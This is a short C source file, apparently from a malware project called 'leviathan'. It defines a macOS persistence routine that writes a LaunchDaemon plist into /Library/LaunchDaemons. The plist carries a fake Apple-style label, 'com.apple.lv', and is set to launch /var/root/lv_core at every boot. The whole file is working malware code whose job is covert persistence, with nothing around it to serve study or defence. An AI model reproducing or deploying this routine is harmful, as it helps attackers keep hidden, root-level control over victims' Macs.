#ifdef __APPLE__
#include "../include/leviathan.h"
void lv_persist_macos_launchd(void){int f=open("/Library/LaunchDaemons/com.apple.lv.plist",O_WRONLY|O_CREAT,0644);if(f>=0){const char*s="<?xml version=\"1.0\"><plist><dict><key>Label</key><string>com.apple.lv</string><key>ProgramArguments</key><array><string>/var/root/lv_core</string></array><key>RunAtLoad</key><true/></dict></plist>\n";write(f,s,strlen(s));close(f);}}
#endif
